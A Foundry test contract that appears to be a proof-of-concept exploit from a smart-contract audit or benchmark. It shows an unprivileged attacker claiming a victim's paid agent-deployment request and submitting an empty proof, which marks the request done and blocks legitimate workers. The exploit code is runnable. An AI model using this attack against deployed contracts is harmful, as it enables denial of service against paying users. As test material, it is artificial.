// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_108_L09_r1 is ExhibitHarness {
    address victim = makeAddr("victim");
    address legitWorker = makeAddr("legitWorker");
    address attacker = makeAddr("attacker");

    function _setupProtocol() internal {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        mockToken.mint(victim, 1000e18);
        vm.startPrank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
        vm.stopPrank();
    }

    function _paidRequest(bytes32 pid) internal returns (bytes32 reqId) {
        vm.prank(victim);
        reqId = blueprint.createAgentWithToken(
            pid, "proposal", address(0), "https://server.example", address(mockToken)
        );
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _setupProtocol();

        _attacker(attacker);
        _victim(victim);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        bytes32 pid1 = bytes32("project-1");
        bytes32 pid2 = bytes32("project-2");
        bytes32 req1 = _paidRequest(pid1);
        bytes32 req2 = _paidRequest(pid2);

        // Probe before: a legitimate worker can pick up a fresh request
        bool okBefore;
        {
            (bool ok,) = address(blueprint).call(
                abi.encodeWithSelector(blueprint.submitDeploymentRequest.selector, pid1, req1)
            );
            okBefore = ok;
        }
        vm.prank(legitWorker);
        _probe("workerPickup", address(blueprint),
            abi.encodeWithSelector(blueprint.submitDeploymentRequest.selector, pid1, req1));
        assertTrue(okBefore, "probe-before failed");

        // Attack: attacker claims the fresh request and submits a bogus empty proof
        vm.startPrank(attacker);
        bool ok = blueprint.submitDeploymentRequest(pid2, req2);
        assertTrue(ok, "attacker pickup failed");
        blueprint.submitProofOfDeployment(pid2, req2, ""); // bogus/empty proof
        vm.stopPrank();

        // Request is now marked GeneratedProof with an empty proof: poisoned completion
        assertEq(bytes(blueprint.getDeploymentProof(req2)).length, 0, "proof not poisoned-empty");
        (, address w) = blueprint.requestDeploymentStatus(req2);
        assertEq(w, attacker, "worker not attacker");

        // Probe after: a fresh legitimate worker cannot pick up the same kind of fresh request
        vm.prank(legitWorker);
        _probe("workerPickup", address(blueprint),
            abi.encodeWithSelector(blueprint.submitDeploymentRequest.selector, pid2, req2));
        (bool okAfter,) = address(blueprint).call(
            abi.encodeWithSelector(blueprint.submitDeploymentRequest.selector, pid2, req2)
        );
        assertFalse(okAfter, "DoS failed: worker still picked up poisoned request");
    }
}
